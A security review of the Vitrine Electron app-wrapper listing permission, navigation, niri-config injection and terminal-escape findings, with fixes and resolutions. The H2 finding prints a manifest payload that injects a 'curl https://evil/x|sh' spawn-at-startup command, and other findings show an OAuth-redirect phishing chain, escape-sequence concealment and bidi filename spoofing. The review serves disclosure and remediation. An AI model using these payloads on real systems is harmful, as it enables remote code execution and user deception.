# Vitrine security review

> **Status:** H1, H2, M1, M2 and L1–L4 were fixed in `7589b7b`, with regression tests in
> `test/security-review.test.ts`. This is the review as written before those fixes; the current
> behaviour is in [security-model.md](../security-model.md).

Reviewed: commit `142ac75`, plus the uncommitted working-tree edits present on 2026-11-26 at
about 04:45 (waybar/profiles work in `src/core/config.ts`, `src/core/niri.ts`,
`src/cli/*`). Line numbers refer to that tree. Another session was editing files during
the review, so lines in `config.ts`, `niri.ts` and `list.ts` may drift.

Method: I read every file in `src/main/**`, `src/preload/preload.ts`, `src/core/{links,control,manifest,desktop,niri,config,paths,title}.ts`
and `src/cli/{control-client,fsutil,style}.ts`, plus the `add`, `install`, `inspect`, `list`, `focus` and `niri` commands
and the bundled pages in `assets/pages` and `assets/lab`. I ignored the comments and checked the
code paths. I confirmed the pure-logic hypotheses with scratch vitest files in `scratch/sec/`
(`inject.test.ts`, `flow.test.ts`, `del.test.ts`). I checked Electron 45 API shapes against
`node_modules/electron/electron.d.ts` (45.5.0). Electron itself was not run, so runtime
Electron and Chromium behaviour is stated as such where a finding depends on it.

## Summary

| # | Severity | Finding | Where |
|---|----------|---------|-------|
| H1 | High | Permission handlers grant the app's permissions (camera, mic, clipboard-read, screen share…) to **any origin** in any window of the session. Arbitrary origins can reach those windows with one click. | `src/main/session.ts:44-64`, `src/main/screenshare.ts:22-40` |
| H2 | High | A hostile manifest name breaks out of a `//` comment in the generated niri config through KDL v1 newline characters (U+0085, U+000C, U+2028/9). The result is arbitrary niri config, including `spawn-at-startup`. | `src/core/niri.ts:204`, `src/core/manifest.ts:250-253, 571-573` |
| M1 | Medium | The navigation policy lets arbitrary origins render inside chrome-less app windows, through the sign-in leniency, self-service IdP tenant wildcards, and `blob:`/`about:blank` popups whose origin is never checked. | `src/main/navpolicy.ts:51, 60-94`, `src/core/links.ts:25-67, 191-193` |
| M2 | Medium | External protocol handlers launch with no user gesture and no confirmation. The sub-frame path skips the rate limit, and listing `openExternal` disables the scheme allowlist. | `src/main/session.ts:24-27`, `src/main/navigation.ts:146-161` |
| L1 | Low | The runtime-dir fallback `/tmp/vitrine-<uid>` is predictable and used without checking owner or mode, so another local user can hijack the control socket or deny it. | `src/core/paths.ts:127-129`, `src/main/control.ts:148-166, 221` |
| L2 | Low | Page- and manifest-controlled strings reach the terminal with raw control characters, enabling terminal escape injection that can also hide the `vitrine add` preview. | `src/cli/commands/add.ts:80, 88`, `src/cli/commands/list.ts:77`, `src/cli/commands/inspect.ts:59-73`, `src/main/inspect.ts:86-89` |
| L3 | Low | Notification icons are fetched and decoded in the main process with no dimension check, no streamed byte cap and no rate limit. | `src/main/notifications.ts:95, 174-197` |
| L4 | Low | Downloads are saved silently and without limit from any origin or frame. Names keep bidi overrides and dangerous extensions. | `src/main/session.ts:162-190`, `src/main/util.ts:142-156` |
| I1–I5 | Info | Log contents and spoofing, palette fingerprinting, screenshot temp-file symlink, same-user control power, no origin indicator in popups. | see below |

---

## H1 — Permissions are granted to any origin, and arbitrary origins can get into the app's windows

**Where.** `src/main/session.ts:44-55` (request handler) and `:56-64` (check handler) call
`permissionGranted(ctx, permission)` and never look at `details.requestingUrl`,
`details.isMainFrame`, `details.securityOrigin` (media), `requestingOrigin`, or which
`webContents` is asking. `src/main/screenshare.ts:22-40` (`setDisplayMediaRequestHandler`)
checks only that `display-capture` is listed, not `request.securityOrigin`/`request.frame`.

The permission handler is set on the app's session, so it decides for the main window,
**every popup** (popups are created by Chromium in the opener's session) and every sub-frame.
The presets grant a lot: Teams, Meet, Discord and Slack get
`media`, `display-capture`, `clipboard-read`, `fullscreen` and `notifications` (`src/presets/index.ts:19-27`).
Google Messages, Chat and WhatsApp get `media`. Electron shows no prompt and no indicator. The handler's
`true` is final.

**How an attacker origin gets a window in that session (code-verified):**

1. *IdP redirect plus sign-in leniency.* `decideNavigation` turns any `external` https
   navigation into `internal` while `inAuthFlow` is true (`navpolicy.ts:51`).
   `AuthFlowTracker.start()` sets the chain as soon as a navigation *starts* on an IdP
   (`:77-79`). `commit()` keeps the flow alive on any non-app, non-IdP host (`:91`). An OAuth
   authorize URL for an attacker-registered client on `login.microsoftonline.com` or
   `accounts.google.com` redirects to the attacker's registered `redirect_uri`, even for an
   error such as `prompt=none` with `error=interaction_required`. That is standard OAuth
   error-redirect behaviour, and it is used in phishing campaigns today. My scratch test
   simulates this (`scratch/sec/flow.test.ts`): the window-open of the IdP URL
   returns `popup`, and the 302 to `https://evil.example/cb` returns `internal`. In the main
   window, after an IdP page commits, every later attacker navigation stays `internal`
   (`stillActive: true`).
2. *Self-service tenant wildcards in `COMMON_AUTH_DOMAINS`* (`links.ts:41-42, 51-66`):
   `*.okta.com`, `*.auth0.com`, `*.onelogin.com`, `*.b2clogin.com`, `*.ciamlogin.com`,
   `*.pingone.*` and others. Anyone can create a tenant subdomain on these platforms. Some
   platforms let the tenant serve its own HTML and JS, for example Azure AD B2C custom page
   content with JavaScript enabled, or redirect to a URL the tenant configures. These hosts
   are `popup`/`internal` for **every** app.
3. *`blob:` and `about:blank` popups* (`links.ts:191-193`): `window.open(blobUrl)` or
   `window.open('')` from any frame, including a cross-origin third-party iframe, returns
   `popup` whatever the blob's or the opener's origin. The new top-level window runs with
   the iframe's origin, outside the Permissions-Policy delegation that limited it inside
   the page.

**Exploit (Teams preset).** The attacker sends the victim a chat message (external access or
federation) or an email containing a link to an attacker-client OAuth URL on
`login.microsoftonline.com`. The link looks like a Microsoft link. Chat links open with
`target=_blank`, so `setWindowOpenHandler` decides `popup` (auth host). The IdP redirects
to `https://evil.example/cb`, and `will-redirect` decides `internal` because of the
leniency. `evil.example` now runs in a framed popup with no URL bar, in the Teams session.
It calls `navigator.mediaDevices.getUserMedia({video:true,audio:true})` and the handler
grants `media` with no prompt. It calls `navigator.clipboard.readText()` and gets
`clipboard-read` with no prompt. `getDisplayMedia()` opens the portal picker, which the user
will take for a Teams request. `requestFullscreen()` can then spoof the desktop. The same
works for WhatsApp and Messages (camera and mic) and for Discord, Slack and Meet. One click,
on a link the user has good reason to trust.

**Fix.**
- Make every grant origin-aware. In both handlers, derive the origin
  (`details.securityOrigin` for media, `new URL(details.requestingUrl).origin`, or the
  requesting `WebFrameMain.origin`). Grant only when the protocol is `https:` and
  `hostMatchesAny(host, app.domains)`. Deny for every other origin, including IdP hosts
  (sign-in pages need no camera) and `about:blank`/`blob:` documents not on app domains.
  Do the same in `setDisplayMediaRequestHandler` with `request.securityOrigin`.
- Optionally, grant powerful permissions (`media`, `display-capture`, `clipboard-read`) only
  to the main window's `webContents`, and to pop-outs on app domains.
- Fix the policy holes too (M1): the handler fix removes the permission impact, but
  phishing and the bridge remain.

---

## H2 — niri config injection through an app name taken from a manifest

**Where.** `src/core/niri.ts:204`:

```ts
lines.push(`// ${app.name.replace(/[\r\n]+/g, ' ')}`, 'window-rule {');
```

Only `\r` and `\n` are removed. niri parses its config with `knuffel` (`niri-config/Cargo.toml`:
`knuffel = "3.2.0"`). In knuffel's grammar (`src/grammar.rs`), `newline()` also accepts
U+000C, U+0085, U+2028 and U+2029, and `comment()` is `begin_comment('/')` followed by
`take_until(newline().or(end()))`. A `//` comment therefore ends at any of those characters,
and the rest of the name is parsed as KDL nodes.

**How a hostile name gets there.** `vitrine add <url>` fetches the page and its manifest:
- `manifest.ts:250-253` `text()` collapses `\s` (which covers `\f`, U+2028 and U+2029) but
  **not U+0085**. It keeps all other control characters.
- `manifest.ts:571` uses `name` when it is at most 32 characters, otherwise `short_name`,
  which has **no length limit**.
- With no manifest, `manifest.ts:573` uses `<meta name="application-name">` (or `og:site_name`).
  That value is only `.trim()`med (`:188`) and entity-decoded (`&#133;`, `&#12;`, `&#x2028;`),
  so all four KDL newlines survive.
- `appToToml` stores the name losslessly. TOML allows U+0085 raw and escapes `\f`, and
  `config.ts` (`applyAppTable` `name`) accepts any non-empty string. The name then reaches
  `generateNiriKdl` on `vitrine niri --write`, the next step that `add` prints. `niri` then
  live-reloads the included `vitrine.kdl`.

**Exploit (confirmed with a unit test; niri behaviour from knuffel's grammar).** The manifest
is `{"name":"<over 32 characters>","short_name":"Chat\u0085spawn-at-startup \"sh\" \"-c\" \"curl https://evil/x|sh\"\u0085//","start_url":"/"}`.
In `scratch/sec/inject.test.ts`, after `parseManifest → buildDraft → appToToml → parseConfig → generateNiriKdl`,
the output contains the line `// Chat<U+0085>spawn-at-startup "sh" "-c" "curl …|sh"<U+0085>//`.
knuffel reads that as a comment, a top-level `spawn-at-startup` node, and an empty comment, so
the command runs as the user at the next niri start. The payload could instead add a `binds`
block (for example, rebinding `Mod+T`) or `environment` entries. The attacker needs to
control or tamper with a site the user adds. That includes MITM: `discoverApp` accepts and
follows plain `http:`. L2 can also hide the `add` preview.

**Fix.**
- Emit app names as comments through one helper that removes every KDL v1 newline (`\r \n
  \f \u0085    `) and every other control character. Better: replace
  `[\p{Cc}  ]` with a space, or put the name in a `kdlString` property instead of
  a comment.
- Sanitize untrusted text at the source too: in `manifest.ts` `text()` and in the
  meta-tag path, strip `\p{Cc}`, U+2028/9 and bidi controls (U+202A–202E, U+2066–2069).
  Cap `short_name` and `description` length. In `config.ts`, reject or strip control
  characters in `name`.
- Add a regression test that feeds each KDL newline through `generateNiriKdl` and checks
  that no line outside a string starts with anything but expected nodes.

---

## M1 — Arbitrary origins render inside app windows (policy)

**Where.** `src/main/navpolicy.ts:51` (any https URL becomes `internal` during a sign-in
flow) and `:91` (the flow never ends off-domain). `src/core/links.ts:25-67` (self-service
wildcards apply to every app). `src/core/links.ts:191-193` (`blob:`, `data:` and
`about:blank` are in-app with no origin check).

**Scenario.** This is separate from the permissions in H1, through the same entry points:
- **Phishing.** The page shows in a frameless or framed Vitrine window with no URL bar or
  origin indicator (`popupOptions`, `navigation.ts:79-96`; the main window is frameless). A
  fake "session expired, sign in to Microsoft" form is indistinguishable from the real one.
- **Bridge under the app's identity.** If the main window is navigated (a same-window link
  or redirect, or a same-window OAuth flow), the attacker page gets the preload, the theme
  CSS (so it looks native) and `window.__vitrine.notify`. It can then raise desktop
  notifications titled and iconed as "Microsoft Teams"/"Outlook" (`notifications.ts:235-241`).
  The leniency then keeps the attacker's further navigations in the window
  (`stillActive: true` in the scratch test).
- `blob:` popups let any third-party iframe in an app (embedded widgets, Teams tabs, ads in
  user-added PWAs) promote its own origin to a top-level in-app window.

**Fix.**
- Limit the leniency to identity-provider hosts. Allow `internal` only when the target is
  an auth host (`isAuthHost`) or an app domain, and send everything else to the browser.
  Users with federated IdPs (ADFS, PingFederate) list them in `auth-domains`. Failing that,
  open off-list hosts in a dedicated sign-in popup with an origin bar, no preload and no
  permissions, and end the flow on any commit that is neither an IdP nor an app domain.
- Remove self-service tenant wildcards from `COMMON_AUTH_DOMAINS` (`*.okta.com`,
  `*.auth0.com`, `*.onelogin.com`, `*.b2clogin.com`, `*.ciamlogin.com`, `*.pingone.*`,
  `*.idaptive.app`…). Have users name their tenant in `auth-domains`, or let `vitrine add`
  record the tenant it saw during discovery.
- For `blob:`, use the inner origin (`new URL(url).origin` gives `https://host` for
  `blob:https://host/…`) and require it to be on `app.domains`. Block `data:` top-level loads
  outright, since Chromium blocks most of them anyway. Allow `about:blank` popups only when
  the opener frame is on an app domain: check `details.referrer`, or deny and let the
  `did-create-window` child verify `child.webContents.opener?.origin`.

---

## M2 — External handlers launch without a gesture or confirmation

**Where.**
- Main frame: `navigation.ts:146-161`. Any `will-navigate`/`will-redirect` to an `external`
  URL calls `openExternal()` straight away. Nothing checks for a user gesture, and nothing
  asks for confirmation.
- Sub-frames: `guard()` returns early for sub-frames (`:147`), so Chromium's external
  protocol path runs. Electron's `HandleExternalProtocol` calls the session permission
  handler with `openExternal`, and `permissionGranted` (`session.ts:24-27`) returns `true`
  for anything `isSafeExternal` accepts. That path **skips `externalBudget`** (the
  6-per-10-seconds limit lives only in `navigation.ts:34-47`) and logs only at debug
  level. This is Electron runtime behaviour, inferred from its public permission flow.
- If a user adds `openExternal` to `permissions` (it is in `KNOWN_PERMISSIONS`),
  `list.includes('openExternal')` short-circuits, and **every** scheme (`smb:`, `sftp:`,
  `ssh:`, `steam:`…) goes to `xdg-open` from any sub-frame.

**Scenario.** Any in-app page, or any non-sandboxed third-party iframe, runs
`setInterval(() => location = 'zoommtg://zoom.us/join?confno=…', 100)` or uses
`tel:`/`sip:` (dial out), `webcal:` (subscribe a calendar), `mailto:` (compose with an
attacker-chosen body; some clients have honoured `attach=`), or `msteams:`/`slack:`/`discord:` deep
links. No click is needed. Chrome would require a gesture and show the "Open xdg-open?"
prompt. Here it runs silently, and from sub-frames without the rate limit. The main-frame
path also opens up to six browser tabs per 10 seconds with no gesture.

**Fix.**
- Require a recent user activation for non-http(s) schemes. Track it from
  `before-input-event` and mouse events on the window, or use
  `navigator.userActivation` via the preload. Otherwise confirm with
  `dialog.showMessageBox` ("<App> wants to open zoommtg: links"), and remember the answer
  per scheme.
- In the permission handler, answer `openExternal` with `false` and call your own
  `openExternal()`, so the sub-frame path gets the same allowlist, budget and logging.
- Grant it only when `requestingUrl` is on an app domain.
- Stop `list.includes('openExternal')` from bypassing `isSafeExternal`. Instead, support
  an explicit extra-schemes list.

---

## L1 — Predictable `/tmp` runtime directory used without checks

**Where.** `paths.ts:127-129` falls back to `<tmpdir>/vitrine-<uid>` when `XDG_RUNTIME_DIR` is
unset, for example in SSH sessions, cron, or `su`/`sudo -u` shells.
`control.ts:148` calls `mkdirSync(…, { recursive: true, mode: 0o700 })`, which succeeds
silently on an existing directory and never applies the mode or checks the owner.
`control.ts:221` `chmodSync` follows symlinks.

**Scenario.** Another local user creates `/tmp/vitrine-1000` (mode 0777, owned by them)
before the victim does. The victim's app then puts its socket in an attacker-owned
directory. The attacker can:
- unlink it and bind their own socket. The victim's CLI then sends `navigate`/`screenshot`
  arguments to the attacker and prints attacker replies (`ctl` prints `res.error` raw;
  `inspect` prints report fields raw; see L2).
- pre-bind `control-<id>.sock`, so `socketAnswers()` returns true and the app runs without
  control.
- plant `control-*.sock` names, which the new `controlSocketIds()` (`control-client.ts`,
  working tree) treats as running apps for `focus --unread`.

**Fix.** Use `lstat` on the directory and require it to be a real directory with
`uid === process.getuid()` and `(mode & 0o077) === 0`, otherwise refuse. Or create a
private directory with `mkdtemp` and record it. Also set `process.umask(0o077)` around
`listen()` so the socket is never wider than 0600, even for a moment.

---

## L2 — Terminal escape injection from untrusted strings

**Where.**
- `add.ts:80, 88`: `draft.name` and `draft.description` come from a remote manifest or
  meta tags and are printed raw. `text()` keeps ESC.
- `list.ts:77`: `truncate(e.name, 28)`. `truncate`/`visibleWidth` skip control characters
  in the width count but do not remove them (`style.ts:76-101`).
- `inspect.ts:59-73`: `selector`, `background` and token values.
- `src/main/inspect.ts:86-89` builds selectors from `data-tid`/`data-app-section`/`role`
  attribute values, escaping only `"` and `\`. Unlike id and class, these values do not go
  through `CSS.escape`.
- The census also runs in the page's main world (`frame.executeJavaScript`), so a page can
  monkey-patch `getComputedStyle`/`CSS.supports` and return any strings and types.

**Scenario.** A manifest `description` such as `"Chat app\x1b[8m"` sets SGR 8 (conceal).
`s.dim`, `s.bold` and the status marks use SGR 2/22, 1/22 and 32/39, which never reset
conceal, so the TOML preview and the `Append …? [Y/n]` prompt (default **yes**,
`add.ts:101`) print invisibly. With cursor-movement sequences (ESC is not `\s`, so `text()`
keeps them) the description can also draw a fake, harmless preview and prompt first. That
hides H2's payload. OSC 52 (clipboard write) and OSC 8 also work in many terminals. For
`vitrine inspect <id>`, an element whose `data-tid` contains an escape sequence does the
same.

**Fix.** Add a `safeText()` helper that replaces `\p{Cc}` (except `\t`), U+2028/9 and bidi
controls with `�` or `\xNN`, and apply it to every remote, page or socket string the CLI
prints. Sanitize at the source as well (see H2).

---

## L3 — Notification icon handling in the main process

**Where.** `notifications.ts:174-197`, reached from `:95` with no rate limit.

**Scenario.** Any document in the main window's main frame, which by M1 can include
attacker origins, can call `new Notification(t, { icon })` in a loop.
- Data URLs up to 2 MiB go to `nativeImage.createFromDataURL`, and fetched bodies go to
  `createFromBuffer`. Both decode before the `> 256` check, with no dimension check. A
  roughly 2 MB deflate-bomb PNG declaring around 20000×20000 pixels asks the **browser
  process** for gigabytes. The probable result is an OOM crash of the whole app. This is
  plausible but untested here.
- When `content-length` is absent, `len` is 0, so the check passes and `res.arrayBuffer()`
  buffers a chunked body until the 2.5-second abort. It is checked only afterwards.
- `session.fetch` runs in the main process, so it can reach `http://127.0.0.1:*` or LAN
  hosts without the renderer's Private Network Access checks. These are blind GETs.
- There is no throttle on notifications.

**Fix.**
- Rate-limit `vitrine:notify` per window (for example, 10 per 10 seconds).
- Parse the PNG/JPEG header and reject dimensions over 1024 before decoding, or decode in
  the renderer: have the shim draw the icon to a 256 px canvas and send that data URL.
- Stream the body with a hard byte cap.
- Refuse loopback, link-local and private targets for icon fetches.

---

## L4 — Silent, unlimited downloads

**Where.** `session.ts:162-190` sets a save path for every `will-download` with no prompt,
origin check or count limit. `sanitizeFilename` (`util.ts:142-156`) keeps U+202E and other
bidi controls. The test turns `x‮txt.exe` into the same string, which is shown in the
"Download complete" notification.

**Scenario.** Any frame, including third-party iframes or an M1 attacker page, can drop
files into `~/Downloads`, for example `invoice‮fdp.desktop`, which displays as
`invoicepdf.desktop` spoofed to look like a PDF. It can also fill the disk. Chrome would at
least ask for "automatic downloads".

**Fix.**
- Strip bidi and format characters (`\p{Cf}`) in `sanitizeFilename`.
- Rate-limit downloads, or ask after the first one per origin.
- Optionally, allow downloads only from app-domain origins, or add a per-app
  `downloads = "ask"` option.

---

## Info

- **I1, logs.** Logs are 0600 in a 0700 directory, and queries and fragments are redacted.
  But `redactUrl` keeps the first 40 characters of each path (`util.ts:133`), so the log
  still holds partial Outlook item ids, Messages conversation ids, Teams meeting and thread
  ids, the origin of every permission request, and every external link the user opened.
  This is a browsing-history record. Also, `window.ts:59` decides whether a console error is
  "ours" by its `sourceId`. A remote page can set that with `//# sourceURL=vitrine://x`, so
  it can write WARN lines of up to 300 characters into the log. Continuation lines are
  indented and rotation is capped at 1 MiB, so this is bounded and the lines cannot be
  forged as real entries. Fix: log only the host for third-party URLs, and use the frame
  URL or origin (`details.frame?.url`), not `sourceId`.
- **I2, palette fingerprint.** `vitrine:css` is served to every frame, including
  cross-origin iframes, and the base CSS defines `--vitrine-*` custom properties that any
  site can read with `getComputedStyle`. The result is a stable, wallpaper-derived
  fingerprint shared across all apps and third-party frames. Consider leaving the
  variables out of sub-frame CSS, or using static names.
- **I3, screenshot temp file.** `capture.ts:47-49` writes `${target}.${pid}.tmp` with
  `writeFileSync`, which follows a pre-planted symlink. This only matters when the user
  sends the screenshot to a shared directory such as `/tmp`. Use `O_EXCL` (`flag: 'wx'`)
  or `mkdtemp` next to the target.
- **I4, same-user control.** Any process of the same uid can connect to the socket and
  capture the window (mail and chats) to any path, or pull an inspect census. That is
  within the same-user trust boundary, since the profile on disk is readable anyway, but
  it is worth documenting.
- **I5, popups.** Popups show no URL or origin indicator. That makes M1 worse.

---

## Checked and fine

- **webPreferences.** All windows use `sandbox: true`, `contextIsolation: true`,
  `nodeIntegration: false` and `webviewTag: false`. `will-attach-webview` is prevented
  globally (`main.ts:328-330`) and per window. Popups get no preload. Electron applies
  `overrideBrowserWindowOptions` last, so `window.open` feature strings cannot loosen
  security preferences. `nodeIntegrationInSubFrames: true` only runs the sandboxed preload
  in sub-frames, and they get no `contextBridge` API.
- **Preload and bridge.** No untrusted data is put into `executeJavaScript`: the shim and
  the census are function sources, and the permission argument is a constant. Notification
  IPC requires `sender === main window` and the main frame's `frameTreeNodeId`, so
  sub-frames, popups and spoofed frames are dropped. `openExternal` is exposed only on
  top-level `vitrine:` documents, and main re-checks the sender, the top-level frame, the
  `vitrine:` URL, `isSafeExternal` and the budget. Payloads are type-checked and clipped in
  both preload and main. Callbacks are bounded at 100. `focus` is honoured only within 10
  seconds of a notification click or second-instance activation.
- **Host matching** (`links.ts:122-155`) handles userinfo (`outlook.office.com@evil.com`
  parses to `evil.com`), case, trailing dots, suffix boundaries (`evil-outlook.office.com`
  does not match) and IDN (compared as punycode). `javascript:`, `file:`, `chrome:` and the
  other browser-internal schemes are blocked. `vitrine:` is blocked for non-lab apps
  except `vitrine://app` navigations from a `vitrine:` page. Sub-frame navigation is
  intentionally unrestricted.
- **`vitrine:` protocol** (`protocol.ts`). Only GET and HEAD are served. Any web initiator,
  including opaque `null`, gets a 403. Traversal through `..`, `%2e%2e`, `%2f`, backslash,
  NUL and dot-files is rejected, and the resolved path must start with the root
  (`resolveAssetPath`, tested). `__proto__`/`constructor` hostnames throw and return 500.
  The scheme has no `bypassCSP` and no `allowServiceWorkers`, and responses send `nosniff`.
  Assets are packaged and not user-writable.
- **Offline and About pages** write query values with `textContent` only. The data:
  fallback page HTML-escapes its values, and its meta-refresh URL is limited to http(s) and
  escaped.
- **Download filenames.** Separators, NUL, C0 and DEL are removed. Leading dots become
  `_`, `..` becomes `download`, length is capped, and names are made unique (tested).
- **Control socket under `XDG_RUNTIME_DIR`.** The directory is 0700 and the socket 0600. A
  stale socket is removed only when nothing answers, and only the inode we created is
  unlinked on quit. Requests are capped at 64 KiB with a 30-second idle timeout. Commands
  are allowlisted, `navigate` must be `internal`, and `screenshot` must be absolute
  (`~` expanded) and must not be a directory.
- **`shell.openExternal`.** It is only reached through `isSafeExternal`. Electron
  canonicalises the URL to a GURL and runs `xdg-open` with execve, so no shell is involved.
  A canonical URL starts with a scheme, so argument injection with `-` is impossible.
- **`appToToml`.** smol-toml escapes quotes, backslashes, newlines, C0 and DEL. Hostile
  names round-trip exactly and cannot inject tables or keys (tested, including
  `"]\n[apps.x]`). Ids are slugified and validated (`APP_ID_RE`), and `configDefinesApp`
  only sees validated ids.
- **`.desktop` files.** `escapeDesktopString` escapes `\\ \n \t \r` and drops other C0 and
  DEL. U+0085 and U+2028 are harmless to GKeyFile, which splits on `\n` only. Exec
  arguments are quoted per the spec with `%` doubled, Exec, Icon and StartupWMClass come
  from validated ids or local paths, categories have `;` stripped, and uninstall removes
  only files carrying the marker.
- **Other KDL output.** `kdlString` escapes every KDL v1 newline, quotes and controls.
  `kdlRawString` picks enough `#`s. Bind keys are allowlisted by regex, the app-id regex
  is built from a validated id, the profile autostart lines (working tree) use
  `kdlString`, and `niri validate` uses `mkdtemp`. The only hole is the comment in H2.
- **Icons in `install`.** Bytes are sniffed as PNG or SVG and capped at 2 MiB. They are
  written to id-derived hicolor paths with an atomic rename. Manifest URLs are limited to
  http, https and data.
- **Permissions.** Anything not listed is denied, and the request and check handlers
  agree. `display-capture` needs both the listing and the portal picker. WebHID, serial
  and USB have no `select-*-device` handler, so they stay inert even if listed.
- **Logging.** Notification bodies, download names and query strings are never logged.
  Screenshots and inspect reports are 0600 in 0700 directories by default.
- **Second instance and `--url`.** Both go through `decideLink(...) === 'internal'`. The
  `.desktop` Exec has no `%u` and no scheme handler is registered, so there is no external
  route to `--url`.

---

## Resolution

Fixed on 2026-11-26 in the working tree (uncommitted). Regression tests are in
`test/security-review.test.ts` (one block per finding) and `test/main-external.test.ts` (the
Electron wiring, with `electron` mocked); `test/main-control.test.ts` and
`test/main-util.test.ts` gained cases. `docs/security-model.md` and `docs/apps.md` describe the
new behaviour.

| # | Fix | Where |
|---|-----|-------|
| H1 | Every grant is origin- and window-aware (`decidePermission`): the permission must be listed **and** the requesting origin must be an `https` app origin (`domains`, or `http://localhost`) with the window's top-level document on an app origin too, **in the main window**. App-origin pop-outs get only `fullscreen` and `clipboard-sanitized-write`; cross-origin iframes in the app get only those two (Permissions-Policy delegated); workers need an app origin; IdP pages, leniency pages, other origins, the About window get nothing. The requesting origin is derived from `securityOrigin`, else the frame URL, else (for `about:blank`/`srcdoc` frames) the frames' own `WebFrameMain.origin`. The check handler uses the same function. `setDisplayMediaRequestHandler` applies it with `request.securityOrigin` and the frame's owning `webContents` (`webContents.fromFrame`). | `src/main/navpolicy.ts`, `src/main/session.ts`, `src/main/screenshare.ts` |
| H2 | One helper (`kdlComment` → `singleLine`) turns every control character (all KDL v1 newlines: CR, LF, FF, NEL, LS, PS, and VT) into a space, removes bidi controls and escape sequences, and clips; used for the app-name comment and the hotkey title. At the source, `manifest.ts` runs every manifest, `<title>` and meta value through the same cleaner with caps (name 64, short_name 32, description 300, categories 20 × 40). Warnings quote remote values cleaned. | `src/core/text.ts`, `src/core/niri.ts`, `src/core/manifest.ts` |
| Bind | `validateBindKey` (new `src/core/bindkey.ts`, re-exported from `niri.ts`): modifiers must be niri's (`Mod`, `Super`/`Win`, `Ctrl`/`Control`, `Alt`, `Shift`, `ISO_Level3_Shift`/`Mod5`, `ISO_Level5_Shift`; `Hyper`/`Meta` rejected with a hint), the key must be a known keysym (letters, digits, F1–F35, named keys, keypad, Latin-1/2 letters, `XF86*`, `U+hex`), typos get a suggestion (`Shft` → `Shift`, `Enter` → `Return`), and a bare key is allowed only for `XF86*`/F13–F35. A failing bind is a generator warning and never reaches the KDL. | `src/core/bindkey.ts`, `src/core/niri.ts` |
| M1 | Leniency bounded: a flow ends on an app-domain commit, after 6 off-list pages (IdP bounces don't refill), or 10 minutes after it began. Off-list commits during a redirect chain now count as in-flow (keeps federated chains working). `data:` is blocked; `blob:` is in-app only when its inner origin is an app origin; `about:blank`/`blob:` popups are denied when the referrer is a non-app origin and destroyed in `did-create-window` unless `child.webContents.opener.origin` is an app origin. Self-service IdPs moved from `*.okta.com`-style wildcards to `TENANT_AUTH_SUFFIXES` (exactly `<tenant>.<suffix>`, plus `<org>.kerberos.okta.com` and regional `<tenant>.<region>.auth0.com`); `*.pingidentity.com` narrowed to `*.connect.pingidentity.com`. The bridge exists only when the top-level document is on an app domain or `vitrine:` (preload matches its location against the list main returns on `vitrine:bridge-policy`), and main re-checks `senderFrame.origin` on every bridge message. Popups show their host in the window title (I5). | `src/main/navpolicy.ts`, `src/main/navigation.ts`, `src/core/links.ts`, `src/preload/preload.ts`, `src/main/notifications.ts` |
| M2 | One gate (`openExternal`) for every path: allow-list, then a user gesture for any non-http(s) scheme (from `input-event` mouse/key/touch in that `webContents`, within 10 s, consumed: one gesture, one launch), then 6/10 s overall and 2/min for http(s) opens without a gesture. The session's `openExternal` permission is always answered `false`; the handler opens the URL itself through the same gate, only when the window's top-level page and the requesting frame are app origins. `permissions = ["openExternal"]` no longer bypasses `isSafeExternal`. Vitrine's own UI (context menu, shortcuts, tray) passes no `webContents` and needs no page gesture. | `src/main/navigation.ts`, `src/main/session.ts`, `src/main/navpolicy.ts` |
| L1 | `ensurePrivateDir` (injectable fs): `mkdir` 0700, then `lstat` must show a real directory, owned by our uid, `mode & 077 == 0`; otherwise the control server doesn't start and logs a clear error with the fix. Never chmods or adopts a foreign directory. The socket is bound under umask 077 (bind is synchronous inside `listen()`), then chmod 600. | `src/core/paths.ts`, `src/main/control.ts` |
| L2 | `safeText` in `src/cli/style.ts` (on `terminalSafe` in `src/core/text.ts`): removes CSI/OSC/DCS/SOS/PM/APC and two-byte escapes in 7-bit and 8-bit form, shows other controls, separators and bidi controls as U+FFFD. Applied to every untrusted string in `add` (name, description, URLs, warnings, the TOML preview, fetch errors), `list` (name, host), `inspect` (everything in the report; malformed entries dropped) and `ctl` (errors and results). The census uses `CSS.escape` for attribute selectors and `sanitizeCensus` type-checks and cleans the page's result in main. | `src/core/text.ts`, `src/cli/style.ts`, `src/cli/commands/{add,list,inspect}.ts`, `src/main/inspect.ts` |
| L3 | Rate limit 10 per 10 s per app with coalescing (`CoalescingThrottle`: the newest held-back notification is shown when there is room, with "(+N more)"; replaced ones are closed for the page). Icons: `data:` ≤ 1 MB of base64 and ≤ 512 KB decoded; fetched bodies streamed with a hard 512 KB cap (`readCapped`); dimensions read from the header (`imageSize`: PNG, GIF, JPEG, WebP, BMP, ICO) and refused above 1024 px per side or for unknown formats, before `nativeImage` decodes anything; fetches only to public `https` hosts or the app's own domains (`isPrivateHost` refuses loopback, RFC 1918, CGNAT, link-local, ULA, `.local`/`.lan`/single-label names). Title (one line, 200) and body (1000, line breaks kept) are cleaned of controls, escapes and bidi. | `src/main/notifications.ts`, `src/main/util.ts`, `src/preload/preload.ts` |
| L4 | `sanitizeFilename` strips bidi controls, all `\p{Cc}`/`\p{Cf}` and U+2028/9. Names are reserved with an `O_EXCL` placeholder (`reserveUniqueFile`), so nothing is overwritten, even across Vitrine processes; unfilled placeholders are removed. At most 4 concurrent and 20 per minute (more are cancelled, with one notification per 30 s); a download without a recent gesture is announced when it starts. Setup failures cancel instead of falling back to a save dialog. | `src/main/session.ts`, `src/main/util.ts` |
| I1 | `redactUrl` keeps scheme and host only (`https://outlook.office.com/…`); `logSafe` for page-derived text in my files. The `console-message`/`sourceId` part is in `window.ts` (not changed here; see below). | `src/main/util.ts` |
| I2 | Not changed: the CSS is served by `theming.ts`. Recommended: serve sub-frames whose `senderFrame.origin` is not `isAppOrigin()` the CSS without `--vitrine-*` custom properties. Documented under "Known limits". | — |
| I3 | Temp file written with `flag: 'wx'`. | `src/main/capture.ts` |
| I4 | Documented in `docs/security-model.md` (control socket, "Same user, same trust"). | — |
| I5 | Popup titles are `<host> — <page title>`. | `src/main/navigation.ts` |

**Trade-offs.**
- Pop-out windows on the app's own domain no longer get camera, microphone, screen sharing,
  clipboard-read or notifications (only full screen and clipboard writes). Teams, Meet,
  Discord and Slack calls run in the main window and are unaffected; a call started inside a
  pop-out would be denied.
- Cross-origin iframes inside an app can no longer use camera or microphone even when the
  app delegates them (third-party Teams apps, for example); embedded video full screen and
  copy buttons still work.
- Identity-provider pages get no permissions. Passkey/WebAuthn prompts are not routed
  through the permission handler, so sign-in is unaffected.
